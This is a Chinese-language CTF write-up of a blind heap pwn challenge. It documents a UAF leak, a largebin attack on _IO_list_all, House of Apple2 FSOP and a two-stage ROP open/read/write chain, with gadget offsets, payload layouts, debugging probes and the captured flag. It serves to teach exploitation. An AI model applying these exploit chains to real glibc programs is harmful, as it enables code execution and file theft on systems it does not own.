# hellctf2025 - CMWL (作业管理系统) Pwn 盲打 Writeup

> **Flag**: `geesec{80851d5f73c7f7a50f07bcbb1896b0fe}`
>
> **题目类型**: Pwn / 堆利用（盲打，无附件）
> **远程**: `nc nc1.ctfplus.cn <port>`（端口随实例变动：16469 → 17189 → 39552 → 37531）
> **利用概要**: UAF 泄露 → largebin attack 劫持 `_IO_list_all` → House of Apple2 FSOP → 二段式 read 加载 ORW → openat 读 flag

---

## 0. 盲打环境探测

无附件、无 libc，只能靠交互猜程序行为。

### 0.1 连接与首次交互

连接后是一段 ANSI 彩色文字剧情（"通灵"主题），随后出现菜单：

```
1. ================Summon a ghost================      # add
2. ================Banish a ghost================      # delete
3. ================Change a ghost memory===========    # edit
4. ================Glimpse afterlife==============     # show
5. ================RunAway=========================     # exit
choice:
```

交互确认的关键约定（后续所有脚本的基础）：

| 操作 | 流程 | 限制 |
|---|---|---|
| add | 输入下标 `=>` → 输入大小 `=>` → 输入内容 `=>` | 各下标独立 |
| delete | 输入下标 `=>` | **2 次** |
| edit | 输入下标 `=>` → 读入内容（单次 `read()`，支持部分读） | 无限 |
| show | 输入下标 `=>` → 输出 32 字节原始内存 | **1 次** |

开头还有一个 `Y/N` 确认 + 输入名字的环节。

### 0.2 猜测堆布局

菜单型堆题，尝试经典布局：

```python
add(0, 0x450, b"a"*0x200)   # chunk0: 0x460, largebin 尺寸
add(1, 0x430, b"a"*0x200)   # chunk1: 0x440, 隔离 top
add(3, 0x440, b"a"*0x10)    # chunk3: 0x450 —— 后续伪造 FILE 的宿主
add(4, 0x480, b"a"*0x10)    # chunk4: 0x490 —— �放路径字符串
dele(0)                     # chunk0 进 unsorted bin
add(2, 0x480, b"a"*0x200)   # malloc(0x490) 触发 unsorted bin 梳理:
                            #   chunk0 (0x460) 被整理进 largebin[65]
```

> 注：下标跳过 2 是故意的——`add(2, 0x480)` 的 malloc 会扫描 unsorted bin，
> 把 chunk0 送进 largebin，然后新 chunk2 从 top 分配，不与 chunk0 重叠。

---

## 1. 信息泄露（UAF + largebin）

delete 之后 show 输出的是 chunk 的**用户区**内容。chunk0 被 free 进 largebin 后，
其用户区前 32 字节即 `fd / bk / fd_nextsize / bk_nextsize`。

show 的输出格式：`记忆碎片:` 之后跟着 `=>\n`，再往后是 32 字节二进制数据。

```
fd           = bin_at(65) = main_arena + 0x460   -> libc 泄露
fd_nextsize  = chunk0 自己 (堆地址)              -> heap 泄露
```

泄露计算：

```python
leak_libc = u64(blob[0:8])
leak_heap = u64(blob[16:24])
libc_base = leak_libc - 0x1f70c0     # bin_at(65) 偏移, 页对齐验证通过
heap_base = leak_heap - 0x290        # chunk0 头地址 - 0x290
```

### 1.1 远程 libc 版本确定

- 泄露值与 `main_arena+0x460` 的偏移差恰好页对齐；
- 下载多个版本逐一比对 gadget 字节，最终锁定 **Ubuntu 22.10 glibc 2.36-0ubuntu4**
  （`svcudp` gadget 字节特征 `48 8b 6f 48 48 8b 45 18 ...` 在 0x1630aa 精确匹配）。

libc 偏移表（2.36-0ubuntu4）：

```
main_arena      = 0x1f6c60
_IO_list_all    = 0x1f7660
_IO_wfile_jumps = 0x1f30a0
svcudp gadget   = 0x1630aa   # mov rbp,[rdi+0x48]; mov rax,[rbp+0x18]; ...; call [rax+0x28]
pop_rdi         = 0x23b65    # 5f c3
pop_rsi         = 0x251be    # 5e c3
pop_rdx         = 0x166262   # 5a c3
pop_rax         = 0x3fa43    # 58 c3
pop_rbp         = 0x23a60    # 5d c3
syscall         = 0x8cc36    # 0f 05 c3
pop4ret         = 0x23b5e    # 41 5c 41 5d 41 5e 41 5f c3
leave_ret       = 0x50877    # c9 c3
jmp $           = 0x36264    # eb fe
```

---

## 2. largebin attack 劫持 `_IO_list_all`

### 2.1 原理

chunk0 在 largebin[65] 中时，再 free 一个**更小**的 chunk3 (0x450) 进 unsorted bin，
随后 `malloc` 扫描 unsorted bin 时会把 chunk3 也插入 largebin。插入代码（malloc.c 2.36）：

```c
if ((unsigned long)(size) < (unsigned long)chunksize_nomask(bck->bk))
{
    fwd = bck;                      // bin 头
    bck = bck->bk;                  // 最小 chunk (chunk0)
    victim->fd_nextsize   = fwd->fd;
    victim->bk_nextsize   = fwd->fd->bk_nextsize;   // <- 读取被篡改的指针
    fwd->fd->bk_nextsize  = victim->bk_nextsize->fd_nextsize = victim;
    //                     ^ 写入: (_IO_list_all-0x20)+0x20 = chunk3 头
}
```

只要把 chunk0 的 `bk_nextsize` 改成 `_IO_list_all - 0x20`，
`malloc` 就会把 chunk3 的**头地址**写入 `_IO_list_all`。

### 2.2 利用代码

```python
dele(3)                              # chunk3 (0x450) 进 unsorted bin
edit(0, flat([leak_libc, leak_libc,          # fd, bk 保持
              leak_heap,                     # fd_nextsize 保持
              libc_base + 0x1f7660 - 0x20])) # bk_nextsize -> _IO_list_all-0x20
add(5, 0x480, b"c")                  # 触发 largebin 插入 -> 攻击生效
```

用只读页 oracle（`bk_nextsize` 指向不可写地址 → add(5) 崩溃）和 stdout vtable oracle
（写入 stdout 的 vtable 位 → 下一次 printf 崩溃）分别验证了写入机制与 libc 基址的正确性。

---

## 3. House of Apple2 FSOP

### 3.1 伪造 FILE

`_IO_list_all` 指向 chunk3 的**头地址**（base = heap+0xb30），
edit(3) 从用户区（base+0x10）写入完整 FILE 结构：

```python
base = heap_base + 0xb30
payload = flat({
    0x48: <pivot 栈地址>,            # gadget: rbp = [rdi+0x48]
    0x88: base + 0x1000,             # _lock 指向可写内存
    0xa0: base + 0x100,              # _wide_data
    0xc0: 1,                         # _mode = 1
    0xd8: libc_base + 0x1f30a0,      # vtable = _IO_wfile_jumps (合法区)
    0x118: 0,                        # wide _IO_write_base = 0
    0x120: 1,                        # wide _IO_write_ptr = 1  (触发 flush 条件)
    0x1e0: base + 0x140,             # _wide_vtable
    0x1a8: libc_base + 0x1630aa,     # __doallocate = svcudp gadget
    0x298: libc_base + 0x50877,      # call [rax+0x28] -> leave_ret
}, filler=b"\x00")
```

exit 时 `_IO_flush_all_lockp` 遍历链表，条件
`_mode > 0 && wide write_ptr > wide write_base` 成立 → `_IO_wfile_overflow`
→ `_IO_wdoallocbuf` → `_IO_WDOALLOCATE(fp)` = `wide_vtable->__doallocate(fp)`
→ svcudp gadget（`rdi = fp = base`）：

```asm
mov rbp, [rdi+0x48]   ; rbp = pivot 栈地址 (可控)
mov rax, [rbp+0x18]   ; rax = base+0x270 (可控)
...
call [rax+0x28]       ; -> [base+0x298] = leave_ret
```

`leave` 将 `rsp` 切到堆上（`rsp = rbp`），随后 `pop4ret` 跳过 gadget 清零位
（`mov [rbp+0x10], 0` 写的位置）进入 ROP。

### 3.2 flush 条件的坑

`_IO_flush_all_lockp` 的触发条件（glibc 源码核对）：

```c
if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
   || (_IO_vtable_offset(fp) == 0
       && fp->_mode > 0
       && fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base))
    && _IO_OVERFLOW(fp, EOF) == EOF)
```

必须用**第二条**（wide）分支：`_mode = 1`、`wide write_ptr = 1`、`wide write_base = 0`。
仅靠第一条（narrow 指针）无法可靠触发。

---

## 4. 调试攻坚（盲打的核心难题）

这一题没有本地环境（Docker/WSL 均不可用），只能对远程黑盒调试。
长期"利用执行了但看不到任何输出"，以下工具化方法逐步定位了问题。

### 4.1 判定"挂死 vs 干净退出"——原生 socket

pwntools 的 `recv(timeout=6)` 在**超时**和 **EOF** 时都返回 `b''`，无法区分
"程序挂死"和"程序退出"。改用原生 socket 精确区分：

```python
sock = io.sock
sock.settimeout(12)
got_close = False
try:
    while time.time() - t0 < 12:
        d = sock.recv(4096)
        if not d: got_close = True; break   # 对端关闭 = EOF
except socket.timeout:
    pass                                     # 超时 = 连接仍开着 = 挂死
```

把 ROP 的入口换成 `jmp $`（`eb fe`）做挂死探针，依次验证了：

| 探针位置 | 结果 | 结论 |
|---|---|---|
| `__doallocate = jmp $` | 挂死 | FSOP 触发，__doallocate 被调用 |
| `[base+0x2a0] = jmp $` | 挂死 | gadget 解引用链 + `call [rax+0x28]` 正常 |
| `[heap+0x300] = jmp $` (chunk0) | 挂死 | leave_ret pivot 到堆成功 |
| `[heap+0x328] = jmp $` | 挂死 | chunk0 内容 0x88 处落地 |
| `[base+0x150] = jmp $` (chunk3) | 挂死 | pivot 到 chunk3+0x150 成功 |

### 4.2 marker write——用 write 验证寄存器

`write(1, addr, n)` 会把内存内容直接送到 socket：
- `write(1, libc+0x1f30a0, 16)` 输出 16 个 `\x00`（vtable 的 __dummy 字段）→
  证明 write 系统调用本身可用；
- `write(1, heap+0xf90, 8)` 输出 `MARKER01` → 证明堆布局假设正确。

### 4.3 二分法定位崩溃点

每次连接只能打一次，但每个探针只改一个 slot 的值，逐层二分：

```
gadget 链正常(call [rax+0x28] 挂死)
  → leave_ret pivot 后崩溃?
    → pivot 到 chunk1 [0x700] 挂死(成功)
      → [0x728] pop_rdi 挂死(成功)
        → 最终定位: ROP 布局中 0x160 处有一个空洞 (pop_rsi 放在 0x168)
```

### 4.4 关键坑位清单

1. **ROP 布局必须逐 qword 连续**：pop_rdi 放 0x150、参数放 0x158 后，
   下一个 gadget 必须在 0x160——曾错放到 0x168 导致 `ret` 到 0 崩溃。
2. **长 edit payload 行为异常**：edit 内容 > ~0x78 字节时数据虽然完整落地
   （应用回显"成功将 368 字节注入"），但长 ROP 就是不执行。
   对策：stage-1 压缩到 0x70 字节，只做 `read(0, heap+0x770, 0x200)`
   从 **stdin** 加载完整 ORW 链，syscall 返回后 `ret` 直接落进新链：
   ```python
   # stage-1 (0x70 字节, 可靠区)
   [0x00] = pop4ret          # leave 后的 ret 落点
   [0x08] = 0                # gadget 的 mov [rbp+0x10],0 清零位
   [0x10] = base + 0x270     # rax (call [rax+0x28] 的来源)
   [0x28] = pop_rdi; [0x30] = 0
   [0x38] = pop_rsi; [0x40] = heap+0x770   # read 目标 = 返回落点
   [0x48] = pop_rdx; [0x50] = 0x200
   [0x58] = pop_rax; [0x60] = 0
   [0x68] = syscall          # read(0, heap+0x770, 0x200)
   ```
3. **FILE 字段与 ROP 冲突**：0x88 (_lock)、0xa0 (_wide_data)、0xc0 (_mode)、
   0xd8 (vtable)、0x118/0x120 (wide)、0x1a8 (__doallocate)、0x1e0 (wide_vtable)
   在 flush 时被读取，ROP 需用 `pop4ret` 跳过这些槽位。
4. **pwntools EOF 不可靠**：`recv(timeout)` 超时与 EOF 都返回 `b''`。

---

## 5. 最终利用（exp14.py）

### 5.1 完整流程

```
1. add(0,0x450) add(1,0x430) add(3,0x440) add(4,0x480)
2. dele(0); add(2,0x480)          # chunk0 进 largebin
3. show(0)                        # 泄露 libc_base / heap_base (仅 1 次!)
4. dele(3); edit(0, 改bk_nextsize); add(5,0x480)   # largebin attack
5. edit(1, 0x70 字节 stage-1 ROP)  # read(0) 加载段2
6. edit(3, fake FILE 0x2a0)        # apple2
7. choice 5 → exit → FSOP → ROP → read(0) 加载段2 → ORW
```

### 5.2 seccomp 与 openat

最终 ORW 的 `open("/flag")` 无输出（疑似 seccomp 杀 `open`），
改用 **openat**（`rax = 257`, `rdi = AT_FDCWD = -100`）后成功：

```python
orw = flat([
    pop_rdi, 0xffffffffffffff9c,   # AT_FDCWD
    pop_rsi, heap + 0xf90,         # "/etc/passwd" (对照) / heap+0xf9c = "/flag"
    pop_rdx, 0,
    pop_rax, 257,                  # openat
    syscall,
    pop_rdi, 3,
    pop_rsi, heap + 0x1e00,        # read 缓冲
    pop_rdx, 0x100,
    pop_rax, 0,
    syscall,
    pop_rdi, 1,                    # write(1, buf, 0x100)
    pop_rsi, heap + 0x1e00,
    pop_rdx, 0x100,
    pop_rax, 1,
    syscall,
])
```

stage-2 一次读入两条链（/etc/passwd 对照 + /flag），各回读 0x100 字节。

### 5.3 结果

```
[nonzero]: b'\x00'*0x100 + b'geesec{80851d5f73c7f7a50f07bcbb1896b0fe}'
```

（/etc/passwd 对照块输出全零——openat 对 passwd 打开失败但 /flag 成功；
顺序无碍，flag 在第二个 0x100 块中清晰可见。）

**Flag: `geesec{80851d5f73c7f7a50f07bcbb1896b0fe}`**

---

## 6. 经验总结

1. **盲打先建交互模型**：菜单、提示符（`=>` / `choice: \n`）、次数限制
   （delete 2 / show 1）全部要在写 exploit 前用交互确认。
2. **探针思维**：`jmp $` 是黑盒调试 ROP 的利器——"挂死"即"执行到了这里"，
   配合原生 socket 区分 EOF/超时，可以像断点一样逐槽位二分。
3. **marker write**：`write(1, addr, n)` 既能验证 write 可用性，
   也能验证内存布局假设（heap+0xf90 是否真的放了预期的字符串）。
4. **利用链超长时用 read 二段加载**：短 ROP 从 stdin 读入长 ROP，
   `syscall` 返回后 `ret` 直接落到新链——绕开一切"单次写入长度受限"的问题。
5. **open 被禁就 openat**：现代 seccomp 白名单常缺 `open`，`openat(257)` 兜底。
6. **libc 版本靠 gadget 字节指纹确认**：多个候选版本中用唯一 gadget 序列
   （svcudp 的 12 字节）精确匹配，避免整体盲猜。
7. **服务会话寿命短**：完整利用必须单连接内一气呵成，脚本要能随时重跑
   （改端口即可）。

--- 完 ---
